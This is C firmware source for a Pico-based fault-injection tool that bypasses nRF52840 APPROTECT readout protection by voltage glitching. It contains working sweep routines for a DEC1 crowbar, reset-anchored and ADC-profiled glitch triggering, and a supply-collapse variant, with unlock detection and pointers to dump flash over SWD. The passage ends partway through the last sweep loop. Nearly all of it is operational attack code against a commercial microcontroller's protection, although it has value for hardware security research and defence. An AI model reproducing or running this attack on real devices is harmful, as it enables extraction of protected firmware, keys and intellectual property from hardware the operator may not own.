/*
 * nRF52840 target support for Raiden-Pico - APPROTECT voltage-glitch bypass.
 *
 * See nrf_target.h for the attack model and references (LimitedResults /
 * atc1441 ESP32_nRF52_SWD). Built on the vendor-neutral swd_* API.
 *
 * Crowbar wiring: the DEC1 crowbar MOSFET is driven by the EXTERNAL-power-mode
 * crowbar gate on GP12 (PIN_CROWBAR_GATE). The glitch paths put the firmware in
 * EXTERNAL power mode so glitch_arm() starts the crowbar pulse SM and
 * glitch_execute() fires GP12 (polarity-aware) in step with each shot. They
 * never drive the GP2 trigger output directly.
 */

#include "nrf_target.h"
#include "swd.h"
#include "glitch.h"
#include "config.h"
#include "target_uart.h"
#include "uart_cli.h"
#include "pico/stdlib.h"
#include "pico/time.h"
#include "hardware/adc.h"
#include "hardware/gpio.h"   // gpio_set_mask / gpio_clr_mask for the supply-collapse glitch

// Power control lives in target_uart.c (declared in target_uart.h). The glitch
// paths use the silent form, target_power_on(true)/target_power_off(true): a bare
// mode-aware GPIO toggle with no USB print, so the fire time measured from
// power-on isn't offset/jittered by uart_cli_send()'s USB blocking.

// Put the firmware into the power/trigger state the DEC1 crowbar glitch needs:
// EXTERNAL power mode (so the GP12 crowbar gate is live and glitch_arm() starts
// the crowbar pulse SM), and the manual (CPU-fired) single-shot trigger path.
// Switching from INTERNAL defaults the gate to active-HIGH (idle LOW) — the
// polarity of a low-side N-FET crowbar on DEC1. An operator who has already set
// EXTERNAL keeps their chosen crowbar polarity.
static void nrf_ensure_crowbar_mode(void)
{
    if (target_get_power_mode() != POWER_MODE_EXTERNAL) {
        target_set_power_mode(POWER_MODE_EXTERNAL);
        target_set_crowbar_polarity(true);
        uart_cli_send("NOTE: switched to EXTERNAL power mode (GP12 crowbar gate, "
                      "active-HIGH) for the nRF DEC1 glitch\r\n");
    }
    glitch_set_trigger_type(TRIGGER_NONE);  // CPU-fired single shot via glitch_execute()
}

uint32_t nrf_connect(void)
{
    // swd_connect() does a line reset + reads DPIDR only; it does NOT require
    // the AHB-AP, so it works even while the part is APPROTECT-locked.
    if (!swd_connect())
        return 0;
    uint32_t dpidr = 0;
    if (!swd_read_dp(DP_DPIDR, &dpidr))
        return 0;
    return dpidr;
}

bool nrf_is_unlocked(void)
{
    // GROUND TRUTH = "can the AHB-AP actually read memory?". CTRL-AP
    // APPROTECTSTATUS bit0 is NOT reliable on nRF52 — it can read PROTECTED while
    // the AHB-AP is in fact OPEN (memory readable), which once hid a chip that was
    // already unlocked for an entire campaign. So treat the part as unlocked if
    // EITHER APPROTECTSTATUS says unprotected OR a known FICR word reads back
    // correctly over the AHB-AP. The FICR read is the authoritative test; on a
    // locked part it simply faults and returns false.
    uint32_t status = 0;
    if (swd_read_ap(NRF_CTRL_AP, NRF_CTRLAP_APPROTECTSTATUS, &status) && (status & 1u))
        return true;
    uint32_t part = 0;
    return swd_read_mem(NRF_FICR_INFO_PART, &part, 1) && (part == 0x52840u);
}

// nRF readout (DPIDR, FICR/flash, memory) is NOT reimplemented here — it is plain
// AHB-AP access once unlocked, so it goes through the generic SWD command family:
//   SWD IDCODE              — DP ID
//   SWD READ 0x10000100 1   — FICR INFO.PART (0x52840) etc.
//   SWD READ 0x0 <n> / SWD MEMDUMP — flash
// This module keeps only the Nordic-specific bits: the glitch and CTRL-AP (AP1)
// ops (APPROTECTSTATUS, soft-reset, ERASEALL) that the generic SWD path doesn't cover.

static void nrf_soft_reset(void)
{
    swd_write_ap(NRF_CTRL_AP, NRF_CTRLAP_RESET, 1);
    sleep_ms(1);
    swd_write_ap(NRF_CTRL_AP, NRF_CTRLAP_RESET, 0);
}

bool nrf_erase_all(void)
{
    if (nrf_connect() == 0) {
        uart_cli_send("ERROR: no SWD link for ERASEALL\r\n");
        return false;
    }
    uart_cli_send("CTRL-AP ERASEALL (mass erase + recover)...\r\n");
    bool w = swd_write_ap(NRF_CTRL_AP, NRF_CTRLAP_ERASEALL, 1);
    uart_cli_printf("  ERASEALL write ack=%d; waiting 600 ms for full-chip erase...\r\n", w);
    sleep_ms(600);                     // nRF52840 full erase ~hundreds of ms; AP faults while busy

    // best-effort status read (don't abort on a transient fault)
    uint32_t status = 0xFFFFFFFF;
    bool r = swd_read_ap(NRF_CTRL_AP, NRF_CTRLAP_ERASEALLSTATUS, &status);
    uart_cli_printf("  ERASEALLSTATUS read=%d val=0x%X (0=done)\r\n", r, (unsigned)status);

    swd_write_ap(NRF_CTRL_AP, NRF_CTRLAP_ERASEALL, 0);
    nrf_soft_reset();
    sleep_ms(150);

    uint32_t dpidr = nrf_connect();
    bool unlocked = (dpidr != 0) && nrf_is_unlocked();
    uart_cli_printf("After erase+reset: DPIDR=0x%08X  APPROTECT=%s\r\n",
                    (unsigned)dpidr, unlocked ? "UNPROTECTED (debug open!)" : "PROTECTED");
    return unlocked;
}

// Forward decl: bring SWD lines hi-Z so they don't back-power the target.
static void nrf_swd_idle(void);

void nrf_glitch_shot(uint32_t delay_us, uint32_t width_cyc)
{
    if (width_cyc > NRF_GLITCH_WIDTH_MAX_CYC) {
        uart_cli_printf("WARN: width %u cyc (>~3us) risks mass-erase; clamping to %u\r\n",
                        (unsigned)width_cyc, (unsigned)NRF_GLITCH_WIDTH_MAX_CYC);
        width_cyc = NRF_GLITCH_WIDTH_MAX_CYC;
    }
    if (width_cyc < NRF_GLITCH_WIDTH_MIN_CYC)
        width_cyc = NRF_GLITCH_WIDTH_MIN_CYC;

    nrf_ensure_crowbar_mode();
    glitch_set_width(width_cyc);

    nrf_swd_idle();
    target_power_off(true);
    glitch_arm();          // arm during the OFF window: glitch_arm()'s PIO program
                           // add/remove + SM init must NOT happen after the delay
                           // wait, or it pushes the real fire late and we overshoot
                           // the early-boot latch window.
    sleep_ms(50);
    target_power_on(true);   // SILENT: target_power_on()'s uart_cli_send/fflush
                                // blocks ~74 us on USB and adds jitter in-path.
    busy_wait_us(delay_us);  // delay now measured cleanly from power-on
    glitch_execute();   // fires the GP12 crowbar pulse; GP22 marker pulses for the scope
    glitch_disarm();    // idle the crowbar gate (GP12) safely after the shot

    uart_cli_printf("SHOT: delay=%u us, width=%u cyc (~%u ns). Trigger scope on GP22.\r\n",
                    (unsigned)delay_us, (unsigned)width_cyc,
                    (unsigned)((width_cyc * 20u) / 3u));
}

// Single shot for RESET-boot scope work (fault-mapping the nRST window): reboot via
// nRST (GP15, VDD stays on), wait `delay_us` from the release edge, fire one crowbar
// pulse. No SWD probe -- so the scope is free to capture the marker (boot survival).
// Trigger the scope on the GP15 RELEASE edge (CH1) and watch the blink marker (CH2):
// boot survived = marker resumes; boot crashed = marker stays static. Pairs with
// nrf_timing_marker.py resetcrashmap to localise the sensitive delay window.
void nrf_glitch_shot_reset(uint32_t delay_us, uint32_t width_cyc, uint32_t reset_hold_us)
{
    if (width_cyc > NRF_GLITCH_WIDTH_MAX_CYC) {
        uart_cli_printf("WARN: width %u cyc (>~3us) risks mass-erase; clamping to %u\r\n",
                        (unsigned)width_cyc, (unsigned)NRF_GLITCH_WIDTH_MAX_CYC);
        width_cyc = NRF_GLITCH_WIDTH_MAX_CYC;
    }
    if (width_cyc < NRF_GLITCH_WIDTH_MIN_CYC)
        width_cyc = NRF_GLITCH_WIDTH_MIN_CYC;
    if (reset_hold_us < 120) reset_hold_us = 120;   // must exceed glitch_arm() PIO setup

    nrf_ensure_crowbar_mode();
    target_power_on(true);       // ensure VDD is ON (idempotent; reset-glitch keeps VDD up,
                                    // does NOT power-cycle) -- without this the part is unpowered
                                    // and the boot/marker never runs.
    glitch_set_width(width_cyc);

    nrf_swd_idle();
    swd_nrst_assert();              // nRST low = reset asserted
    glitch_arm();                  // arm during the hold so PIO setup is absorbed
    busy_wait_us(reset_hold_us);
    gpio_set_dir(SWD_NRST_PIN, GPIO_OUT);
    gpio_put(SWD_NRST_PIN, 1);      // crisp active-high release edge (scope trigger on GP15)
    busy_wait_us(delay_us);         // delay measured from the release edge
    glitch_execute();               // crowbar on GP12 -> DEC1; GP22 marker pulses
    glitch_disarm();                // idle the crowbar gate (GP12) safely after the shot

    uart_cli_printf("SHOTRST: delay=%u us from nRST release, width=%u cyc, hold=%u us. "
                    "Trigger scope on GP15 release.\r\n",
                    (unsigned)delay_us, (unsigned)width_cyc, (unsigned)reset_hold_us);
}

// ---------------------------------------------------------------------------
// EXPERIMENTAL: GP26 (ADC0) boot-rail profiling + voltage-referenced trigger.
//
// On the dongle DEC1 is unreachable, so GP26 is tapped on VDD. The VDD rail ramps,
// plateaus, then shows a small LOAD-STEP DROOP when the core goes active (boot-ROM ->
// app). That droop ≈ app-start, and the APPROTECT read sits just BEFORE it — so the
// profile can auto-suggest the glitch delay window instead of a blind 300 us sweep.
//
// Two modes (chosen by width_cyc):
//   width_cyc == 0  -> PROFILE: cold power-cycle, capture the rail, detect the
//                      app-start droop, and print a SUGGESTED `TARGET GLITCH APPROTECT`
//                      window (read precedes the droop). No GPIO fire.
//   width_cyc  > 0  -> TRIGGER: on the first up-crossing of `thresh_mv`, wait
//                      `offset_us`, then fire the glitch engine (GP22 marker pulses;
//                      GP12 crowbar in EXTERNAL mode, else the GP2 pulse).
//
// Keeps the CURRENT power mode, so it runs on the INTERNAL ganged-pin supply with no FET.

#define NRF_VTRIG_BUF_N 1024

static inline uint32_t nrf_raw_to_mv(uint16_t raw) { return ((uint32_t)raw * 3300u) / 4095u; }

static void nrf_vtrig_profile(uint32_t thresh_mv, uint32_t timeout_us)
{
    static uint16_t buf[NRF_VTRIG_BUF_N];
    uint32_t iv = timeout_us / NRF_VTRIG_BUF_N;
    if (iv < 2) iv = 2;                              // ADC conversion floor (~2 us)

    nrf_swd_idle();
    target_power_off(true);
    sleep_ms(18);                                    // cold discharge

    // Monitor nRST (GP15) as a high-Z input so the target's internal reset pull-up
    // owns the line: it reads LOW while the target is unpowered / held in reset and
    // rises when internal reset de-asserts. That LOW->HIGH edge is the POR ->
    // reset-release anchor (the EARLY bound of the APPROTECT-read search window).
    //
    // If the user has an active HOLD (SWD RESET HOLD drives GP15 OUT-low), do NOT
    // reconfigure the pin — that would silently release the hold. Preserve it and skip
    // the measurement; the core then stays in reset so the profile also shows no droop
    // (the boot-droop differential depends on the hold surviving the profile).
    bool nrst_held = gpio_is_dir_out(SWD_NRST_PIN) && !gpio_get_out_level(SWD_NRST_PIN);
    if (!nrst_held) {
        gpio_init(SWD_NRST_PIN);
        gpio_set_dir(SWD_NRST_PIN, GPIO_IN);
        gpio_disable_pulls(SWD_NRST_PIN);            // read the target level, not a Pico pull
    }
    int32_t nrst_rel_us   = -1;
    bool    nrst_seen_low = false;

    target_power_on(true);
    uint32_t t0 = time_us_32();
    for (uint32_t n = 0; n < NRF_VTRIG_BUF_N; n++) {
        uint32_t slot = t0 + n * iv;
        while ((int32_t)(time_us_32() - slot) < 0) tight_loop_contents();
        buf[n] = adc_read();
        if (!nrst_held) {
            if (!gpio_get(SWD_NRST_PIN)) nrst_seen_low = true; // confirm it starts low
            else if (nrst_rel_us < 0 && nrst_seen_low)
                nrst_rel_us = (int32_t)(n * iv);               // first rise after a confirmed low
        }
    }
    uint32_t coverage = NRF_VTRIG_BUF_N * iv;

    uint16_t peak = 0;
    for (uint32_t n = 0; n < NRF_VTRIG_BUF_N; n++) if (buf[n] > peak) peak = buf[n];

    uint32_t thresh_raw = (thresh_mv * 4095u) / 3300u;
    int32_t cross_us = -1;
    for (uint32_t n = 0; n < NRF_VTRIG_BUF_N; n++)
        if (buf[n] >= thresh_raw) { cross_us = (int32_t)(n * iv); break; }

    // Droop detection anchors on a CONFIRMED plateau so the rising ramp (whose samples
    // sit far below peak) is never mistaken for a droop. First find a stable plateau =
    // PLAT_RUN consecutive samples within PEAK_BAND of peak; only THEN hunt the droop =
    // a sustained run of samples >= DROOP_DELTA below peak (the core-active load step).
    const uint16_t PEAK_BAND   = 8;    // ~6 mV: rail has topped out when this close to peak
    const uint16_t DROOP_DELTA = 25;   // ~20 mV step down = the app-start droop
    const uint32_t DROOP_RUN   = 6;    // consecutive samples below peak, to reject ADC noise
    const uint32_t PLAT_RUN    = 8;    // consecutive near-peak samples to confirm a stable plateau

    int32_t plat_idx = -1;
    {
        uint32_t run = 0;
        for (uint32_t n = 0; n < NRF_VTRIG_BUF_N; n++) {
            if ((uint32_t)buf[n] + PEAK_BAND >= peak) {
                if (run == 0) plat_idx = (int32_t)n;
                if (++run >= PLAT_RUN) break;
            } else { run = 0; plat_idx = -1; }
        }
    }

    int32_t droop_idx = -1;
    if (plat_idx >= 0) {
        uint32_t run = 0; int32_t onset = -1;
        for (uint32_t n = (uint32_t)plat_idx; n < NRF_VTRIG_BUF_N; n++) {
            if ((uint32_t)buf[n] + DROOP_DELTA <= peak) {
                if (run == 0) onset = (int32_t)n;
                if (++run >= DROOP_RUN) { droop_idx = onset; break; }
            } else { run = 0; onset = -1; }
        }
    }

    uart_cli_printf("VTRIG PROFILE: peak=%u mV | %u samples @ ~%u us (coverage ~%u us)\r\n",
                    (unsigned)nrf_raw_to_mv(peak), (unsigned)NRF_VTRIG_BUF_N,
                    (unsigned)iv, (unsigned)coverage);
    if (cross_us >= 0)
        uart_cli_printf("  crossed %u mV at t=+%d us\r\n", (unsigned)thresh_mv, (int)cross_us);
    if (nrst_held)
        uart_cli_send("  nRST HELD LOW by session (SWD RESET HOLD) — reset-release not measured; RELEASE to measure\r\n");
    else if (nrst_rel_us >= 0)
        uart_cli_printf("  nRST released (reset de-asserted) at t=+%d us after power-on\r\n",
                        (int)nrst_rel_us);
    else if (nrst_seen_low)
        uart_cli_send("  nRST stayed LOW all window (core held in reset, or rise beyond coverage)\r\n");
    else
        uart_cli_send("  nRST read HIGH from t=0 (no clean low seen — check wiring / target pull-up)\r\n");

    uart_cli_send("  ramp t_us:mV ->");
    uint32_t dec = NRF_VTRIG_BUF_N / 24; if (dec == 0) dec = 1;
    for (uint32_t n = 0; n < NRF_VTRIG_BUF_N; n += dec)
        uart_cli_printf(" %u:%u", (unsigned)(n * iv), (unsigned)nrf_raw_to_mv(buf[n]));
    uart_cli_send("\r\n");

    if (droop_idx >= 0) {
        uint32_t t_droop = (uint32_t)droop_idx * iv;
        // The APPROTECT read precedes app-start (the droop) by ~100-200 us (iceman).
        uint32_t d_hi = (t_droop > 30)  ? t_droop - 30  : 0;
        uint32_t d_lo = (t_droop > 230) ? t_droop - 230 : 0;
        uart_cli_printf("  APP-START droop at ~%u us (VDD load step = core active); "
                        "APPROTECT read is just before it.\r\n", (unsigned)t_droop);
        if (nrst_rel_us >= 0) {
            uint32_t rel_hi = (t_droop > (uint32_t)nrst_rel_us)
                            ? (t_droop - (uint32_t)nrst_rel_us) + 50   // release-frame span + margin
                            : 0;
            uart_cli_printf("  NOTE: APPROTECT read is bounded in [%d..%u] us "
                            "(reset-release..core-start droop).\r\n"
                            "        Published nRF52840 glitches fire within a few us of reset-release, so the\r\n"
                            "        EARLY end is the likelier anchor. PREFER the release-anchored sweep below\r\n"
                            "        (cold reload + no PSU-ramp jitter — delay is from the nRST edge, not power-on):\r\n",
                            (int)nrst_rel_us, (unsigned)t_droop);
            uart_cli_printf("  >>> TARGET GLITCH APPROTECTREL 0 %u 2 225 265 5 18 100\r\n",
                            (unsigned)rel_hi);
        }
        uart_cli_printf("  >>> power-on-frame fallback window %u..%u us:\r\n",
                        (unsigned)d_lo, (unsigned)d_hi);
        uart_cli_printf("  >>> TARGET GLITCH APPROTECT %u %u 2 225 265 5 18 100\r\n",
                        (unsigned)d_lo, (unsigned)d_hi);
    } else {
        uart_cli_send("  no app-start droop detected (flat plateau) — raise timeout_us, or the "
                      "load step is too small on this tap; fall back to default 1050..1350.\r\n");
    }
}

void nrf_glitch_vtrig(uint32_t thresh_mv, uint32_t timeout_us,
                      uint32_t offset_us, uint32_t width_cyc)
{
    if (timeout_us == 0) timeout_us = 3000;
    if (thresh_mv == 0)  thresh_mv  = 1000;

    // RP2350-safe ADC init: adc_init() + adc_select_input() only. Do NOT call
    // adc_gpio_init() — it latches GP26 HIGH on RP2350 (confirmed bench bug); the
    // analog mux samples the pin regardless. GP26 = ADC0.
    adc_init();
    adc_select_input(0);

    if (width_cyc == 0) { nrf_vtrig_profile(thresh_mv, timeout_us); return; }

    // TRIGGER mode: real-time poll + fire on the up-crossing.
    if (width_cyc > NRF_GLITCH_WIDTH_MAX_CYC) {
        uart_cli_printf("WARN: width %u cyc (>~3us) risks mass-erase; clamping to %u\r\n",
                        (unsigned)width_cyc, (unsigned)NRF_GLITCH_WIDTH_MAX_CYC);
        width_cyc = NRF_GLITCH_WIDTH_MAX_CYC;
    }
    if (width_cyc < NRF_GLITCH_WIDTH_MIN_CYC)
        width_cyc = NRF_GLITCH_WIDTH_MIN_CYC;
    uint32_t thresh_raw = (thresh_mv * 4095u) / 3300u;

    glitch_set_trigger_type(TRIGGER_NONE);           // CPU-fired
    glitch_set_width(width_cyc);

    nrf_swd_idle();
    target_power_off(true);
    glitch_arm();                                    // PIO setup absorbed in the OFF window
    sleep_ms(18);

    uint16_t peak = 0; int32_t t_cross = -1; bool fired = false;
    target_power_on(true);
    uint32_t t0 = time_us_32();
    for (;;) {
        uint16_t raw = adc_read();
        uint32_t t = time_us_32() - t0;
        if (raw > peak) peak = raw;
        if (t_cross < 0 && raw >= thresh_raw) {
            t_cross = (int32_t)t;
            busy_wait_us(offset_us);
            glitch_execute();                        // GP22 marker (+ crowbar GP12 / GP2)
            fired = true;
        }
        if (fired) break;
        if (t >= timeout_us) break;
    }
    glitch_disarm();

    uart_cli_printf("VTRIG TRIGGER: thresh=%u mV | peak=%u mV | width=%u cyc\r\n",
                    (unsigned)thresh_mv, (unsigned)nrf_raw_to_mv(peak), (unsigned)width_cyc);
    if (t_cross >= 0)
        uart_cli_printf("  crossed at +%d us -> FIRED at +%d us (offset %u). Scope GP22.\r\n",
                        (int)t_cross, (int)(t_cross + (int32_t)offset_us), (unsigned)offset_us);
    else
        uart_cli_printf("  threshold NOT reached (peak %u mV) — raise timeout / lower threshold\r\n",
                        (unsigned)nrf_raw_to_mv(peak));
}

// Drive both SWD lines LOW (output 0) before cutting VDD, so they can't
// back-power the nRF through its clamp diodes while the rail is collapsed.
// Matches atc1441 (SWCLK low before power-cycle). We deliberately skip the
// graceful swd_deinit() here: the target is about to be power-cycled (debug
// state is discarded anyway) and swd_deinit's power-down wait would add ~50 ms
// to every attempt. swd_connect() fully re-initialises these pins on the next probe.
static void nrf_swd_idle(void)
{
    gpio_init(SWD_SWCLK_PIN);
    gpio_set_dir(SWD_SWCLK_PIN, GPIO_OUT);
    gpio_put(SWD_SWCLK_PIN, 0);
    gpio_init(SWD_SWDIO_PIN);
    gpio_set_dir(SWD_SWDIO_PIN, GPIO_OUT);
    gpio_put(SWD_SWDIO_PIN, 0);
}

bool nrf_glitch_approtect(uint32_t delay_start_us, uint32_t delay_end_us,
                          uint32_t delay_step_us, uint32_t width_start_cyc,
                          uint32_t width_end_cyc, uint32_t width_step_cyc,
                          uint32_t power_off_ms, uint32_t settle_ms,
                          uint32_t max_attempts, bool anchor_release)
{
    // Max time to wait for the nRST reset-release edge after power-on before giving
    // up on an attempt (release measured ~450 us on PCA10059; generous ceiling).
    const uint32_t NRF_REL_WAIT_US = 4000;

    if (delay_step_us == 0)
        delay_step_us = 1;
    if (delay_end_us < delay_start_us)
        delay_end_us = delay_start_us;

    // Clamp the width sweep to the nRF52840 safe band (67ns-3us). A pulse longer
    // than ~3 us risks latching a mass-erase instead of an APPROTECT-bypass
    // fault, which would wipe the flash we want to read.
    if (width_start_cyc < NRF_GLITCH_WIDTH_MIN_CYC) {
        uart_cli_printf("WARN: width_start %u<%u; raising to %u (~67ns floor)\r\n",
                        (unsigned)width_start_cyc, (unsigned)NRF_GLITCH_WIDTH_MIN_CYC,
                        (unsigned)NRF_GLITCH_WIDTH_MIN_CYC);
        width_start_cyc = NRF_GLITCH_WIDTH_MIN_CYC;
    }
    if (width_end_cyc > NRF_GLITCH_WIDTH_MAX_CYC) {
        uart_cli_printf("WARN: width_end %u>%u risks mass-erase; clamping to %u (~3us)\r\n",
                        (unsigned)width_end_cyc, (unsigned)NRF_GLITCH_WIDTH_MAX_CYC,
                        (unsigned)NRF_GLITCH_WIDTH_MAX_CYC);
        width_end_cyc = NRF_GLITCH_WIDTH_MAX_CYC;
    }
    if (width_end_cyc < width_start_cyc)
        width_end_cyc = width_start_cyc;
    if (width_step_cyc == 0)
        width_step_cyc = 1;

    nrf_ensure_crowbar_mode();

    uart_cli_send("=== nRF52840 APPROTECT glitch (delay x width sweep) ===\r\n");
    uart_cli_printf("delay %u..%u us step %u | width %u..%u cyc step %u (~%u..%u ns) | "
                    "off %u ms | settle %u ms | max %u\r\n",
                    (unsigned)delay_start_us, (unsigned)delay_end_us, (unsigned)delay_step_us,
                    (unsigned)width_start_cyc, (unsigned)width_end_cyc, (unsigned)width_step_cyc,
                    (unsigned)((width_start_cyc * 20u) / 3u), (unsigned)((width_end_cyc * 20u) / 3u),
                    (unsigned)power_off_ms, (unsigned)settle_ms, (unsigned)max_attempts);
    if (anchor_release)
        uart_cli_send("ANCHOR: delay measured from the DETECTED nRST(GP15) reset-release edge "
                      "(cold reload, PSU-ramp jitter removed).\r\n");
    else
        uart_cli_send("ANCHOR: delay measured from power-on (tracks the VDD ramp / supply).\r\n");
    uart_cli_send("Crowbar GP12 -> DEC1. Width inner / delay outer. Power-cycle Pico to abort.\r\n");

    // For release-anchored mode, read GP15 as a high-Z input so the target's internal
    // reset pull-up owns the line and we can time its LOW->HIGH (reset-release) edge.
    if (anchor_release) {
        gpio_init(SWD_NRST_PIN);
        gpio_set_dir(SWD_NRST_PIN, GPIO_IN);
        gpio_disable_pulls(SWD_NRST_PIN);
    }

    // PRE-FLIGHT: confirm the part is actually LOCKED before wasting a sweep on it.
    // A chip left open by a prior ERASEALL/ERASEUICR once read "PROTECTED" via the
    // unreliable APPROTECTSTATUS bit, and a whole campaign ran against an open part.
    // nrf_is_unlocked() now does a real AHB FICR read, so this catches that for real.
    nrf_swd_idle();
    target_power_off(true); sleep_ms(power_off_ms);
    target_power_on(true);  sleep_ms(settle_ms);
    if (nrf_connect() == NRF_DPIDR && nrf_is_unlocked()) {
        uart_cli_send("\r\n*** ABORT: part is ALREADY OPEN (debug unprotected) before any "
                      "glitch — nothing to do. Re-lock UICR.APPROTECT, then retry. ***\r\n");
        uart_cli_send("    use 'SWD IDCODE' / 'SWD READ 0x0 <n>' to inspect the open part\r\n");
        glitch_disarm();
        return false;
    }

    uint32_t delay_us = delay_start_us;
    uint32_t width = width_start_cyc;
    uint32_t disrupt_count = 0;   // boot crashes (DPIDR lost) - localises the effective window
    uint32_t no_edge_count = 0;   // release-anchored: shots where the nRST edge never arrived

    for (uint32_t attempt = 1; attempt <= max_attempts; attempt++) {
        glitch_set_width(width);

        // --- power cycle the target; arm during the OFF window so glitch_arm()'s
        //     ~90 us of PIO setup is absorbed before power-on instead of being
        //     added AFTER the delay wait (which overshot the latch window). ---
        nrf_swd_idle();
        target_power_off(true);
        glitch_arm();
        sleep_ms(power_off_ms);
        target_power_on(true);   // SILENT: avoid the ~74 us blocking USB print
                                    // in target_power_on() that offsets+jitters the fire.

        // --- establish the timing anchor ---
        // Release-anchored: spin until GP15 (nRST) rises = internal reset de-asserted,
        // then measure `delay_us` from THAT edge (removes the power-on->release jitter).
        // If the edge never comes within NRF_REL_WAIT_US, fall back to the power-on
        // frame for this shot and count it, so a wiring fault can't silently stall.
        if (anchor_release) {
            uint32_t t_on = time_us_32();
            bool edge = false;
            while ((uint32_t)(time_us_32() - t_on) < NRF_REL_WAIT_US) {
                if (gpio_get(SWD_NRST_PIN)) { edge = true; break; }
            }
            if (!edge) no_edge_count++;
        }

        // --- wait into the early-boot APPROTECT-latch window, then fire ---
        busy_wait_us(delay_us);
        glitch_execute();   // fires the GP12 crowbar pulse for `width` cycles

        // --- let the core settle, then probe SWD ---
        sleep_ms(settle_ms);

        uint32_t dpidr = nrf_connect();
        if (dpidr == NRF_DPIDR && nrf_is_unlocked()) {
            uart_cli_printf("\r\n*** UNLOCKED on attempt %u (delay=%u us, "
                            "width=%u cyc) ***\r\n", (unsigned)attempt,
                            (unsigned)delay_us, (unsigned)width);
            uart_cli_send("    debug OPEN — read it with 'SWD IDCODE' and 'SWD READ 0x0 <n>' (FICR/flash)\r\n");
            glitch_disarm();
            return true;
        }

        // Log boot disruptions (DPIDR lost = glitch crashed the core) to localise
        // the effective window. Capped so it can't flood the link.
        if (dpidr != NRF_DPIDR && disrupt_count < 80) {
            disrupt_count++;
            uart_cli_printf("DISRUPT #%u attempt %u delay=%u us width=%u cyc dpidr=0x%08X\r\n",
                            (unsigned)disrupt_count, (unsigned)attempt,
                            (unsigned)delay_us, (unsigned)width, (unsigned)dpidr);
        }

        if ((attempt % 256) == 0) {
            uart_cli_printf("  attempt %u/%u  delay=%u us  width=%u cyc  disrupts=%u\r\n",
                            (unsigned)attempt, (unsigned)max_attempts,
                            (unsigned)delay_us, (unsigned)width, (unsigned)disrupt_count);
        }

        // advance: width inner, delay outer
        width += width_step_cyc;
        if (width > width_end_cyc) {
            width = width_start_cyc;
            delay_us += delay_step_us;
            if (delay_us > delay_end_us)
                delay_us = delay_start_us;
        }
    }

    glitch_disarm();
    if (anchor_release && no_edge_count > 0)
        uart_cli_printf("WARN: nRST release edge missed on %u shot(s) — check GP15<->nRST wiring / "
                        "target pull-up (those shots fell back to the power-on frame).\r\n",
                        (unsigned)no_edge_count);
    uart_cli_send("No unlock. Narrow delay around the DEC1 boot window and retry.\r\n");
    return false;
}

// ---------------------------------------------------------------------------
// EXPERIMENTAL: APPROTECT bypass by SUPPLY COLLAPSE on the power pin(s).
// See the header. The active power mask IS the target supply here (single-GP10 or
// ganged INTERNAL feed), so pulling it LOW mid-boot sinks VDD through the GPIO
// low-side transistor. width_* is in MICROSECONDS. Delay comes from the VTRIG/SWEEP
// profile (just before the app-start droop).
bool nrf_glitch_approtect_vdd(uint32_t delay_start_us, uint32_t delay_end_us,
                              uint32_t delay_step_us, uint32_t width_start_us,
                              uint32_t width_end_us, uint32_t width_step_us,
                              uint32_t power_off_ms, uint32_t settle_ms,
                              uint32_t max_attempts)
{
    if (delay_step_us == 0) delay_step_us = 1;
    if (delay_end_us < delay_start_us) delay_end_us = delay_start_us;
    if (width_start_us == 0) width_start_us = 1;
    if (width_end_us < width_start_us) width_end_us = width_start_us;
    if (width_step_us == 0) width_step_us = 1;

    uint32_t mask = target_power_active_mask();
    bool ganged = (mask & ~(1u << 10)) != 0;

    adc_init();
    adc_select_input(0);   // GP26 = ADC0, VDD tap

    uart_cli_send("=== nRF52840 APPROTECT glitch (SUPPLY-COLLAPSE on power pins, delay x width) ===\r\n");
    uart_cli_printf("delay %u..%u us step %u | width %u..%u us step %u | off %u ms | settle %u ms | max %u\r\n",
                    (unsigned)delay_start_us, (unsigned)delay_end_us, (unsigned)delay_step_us,
                    (unsigned)width_start_us, (unsigned)width_end_us, (unsigned)width_step_us,
                    (unsigned)power_off_ms, (unsigned)settle_ms, (unsigned)max_attempts);
    uart_cli_printf("Pulling power mask 0x%08X (%s) LOW to dip VDD. Power-cycle Pico to abort.\r\n",
                    (unsigned)mask, ganged ? "GP10/11/12 ganged" : "GP10 only");

    // PRE-FLIGHT 1: the part must actually be LOCKED (a real AHB FICR read, not the
    // unreliable APPROTECTSTATUS bit) — else the whole sweep is wasted on an open part.
    nrf_swd_idle();
    target_power_off(true); sleep_ms(power_off_ms);
    target_power_on(true);  sleep_ms(settle_ms);
    if (nrf_connect() == NRF_DPIDR && nrf_is_unlocked()) {
        uart_cli_send("\r\n*** ABORT: part is ALREADY OPEN (debug unprotected) before any glitch. ***\r\n");
        uart_cli_send("    use 'SWD IDCODE' / 'SWD READ 0x0 <n>' to inspect the open part\r\n");
        return false;
    }

    // PRE-FLIGHT 2: measure the collapse dip on GP26 at the widest width, so we know
    // whether the GPIO sink can move the rail at all (if not, a DEC1 crowbar FET is
    // required and the sweep below cannot possibly fault the read).
    uint32_t probe_delay = (delay_start_us + delay_end_us) / 2;
    nrf_swd_idle();
    target_power_off(true); sleep_ms(power_off_ms);
    target_power_on(true);
    busy_wait_us(probe_delay);
    uint16_t pre = adc_read();
    gpio_clr_mask(mask);                              // COLLAPSE
    busy_wait_us(width_end_us / 2 + 1);
    uint16_t mid = adc_read();                        // sample mid-collapse
    busy_wait_us(width_end_us - (width_end_us / 2 + 1) + 1);
    gpio_set_mask(mask);                              // RESTORE
    sleep_ms(settle_ms);
    uint32_t pre_mv = nrf_raw_to_mv(pre), mid_mv = nrf_raw_to_mv(mid);
    int32_t dip = (int32_t)pre_mv - (int32_t)mid_mv;
    uart_cli_printf("COLLAPSE dip probe @%u us, width %u us: VDD %u -> %u mV (dip %d mV)\r\n",
                    (unsigned)probe_delay, (unsigned)width_end_us,
                    (unsigned)pre_mv, (unsigned)mid_mv, (int)dip);
    if (dip < 150) {
        uart_cli_send("WARN: collapse dip < 150 mV — the GPIO sink is too weak for this board's VDD "
                      "bulk cap to fault the read; a DEC1 crowbar FET is likely required. "
                      "Running the sweep anyway.\r\n");
    }

    // SWEEP: cold power-cycle, wait `delay`, collapse VDD for `width`, restore, check lock.
    uint32_t delay_us = delay_start_us, width_us = width_start_us;
    uint32_t disrupt_count = 0;
    for (uint32_t attempt = 1; attempt <= max_attempts; attempt++) {
        nrf_swd_idle();
        target_power_off(true);
        sleep_ms(power_off_ms);
        target_power_on(true);       // SILENT: no blocking USB print to jitter the fire

        busy_wait_us(delay_us);
        gpio_clr_mask(mask);          // COLLAPSE VDD (power pins -> GND via GPIO)
        busy_wait_us(width_us);
        gpio_set_mask(mask);          // RESTORE (power pins -> source)
